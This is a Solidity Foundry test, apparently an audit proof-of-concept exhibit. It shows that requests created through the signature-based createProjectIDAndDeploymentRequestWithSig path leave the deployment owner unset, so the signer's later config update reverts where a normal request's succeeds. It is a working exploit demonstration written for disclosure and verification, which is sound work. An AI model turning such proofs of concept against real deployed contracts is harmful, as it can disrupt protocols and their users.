// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L01_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;

    function exploit() internal override {
        address signer = vm.addr(PK);
        _impact("token_decimals", 18);

        // Normal protocol setup: enable payment token
        blueprint.addPaymentAddress(address(mockToken));

        // --- Before: normal request via createAgentWithToken sets deploymentOwners ---
        bytes32 projectId1 = keccak256("project1");
        vm.prank(signer);
        bytes32 req1 = blueprint.createAgentWithToken(
            projectId1, "proposal1", dummyAddress, "server1", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId1, req1);

        bytes memory data1 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), projectId1, req1, "config1"
        );
        vm.prank(signer);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "normal update should succeed");

        // --- Attack: WithSig request leaves deploymentOwners[requestID] == 0 ---
        bytes32 projectId2 = keccak256("project2");
        string memory proposal2 = "proposal2";
        string memory server2 = "server2";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId2, proposal2, server2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address relayer = address(0xBEEF);
        vm.prank(relayer);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequestWithSig(
            projectId2, proposal2, server2, sig
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId2, req2);

        bytes memory data2 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), projectId2, req2, "config2"
        );
        vm.prank(signer);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "WithSig request update should revert");
    }
}
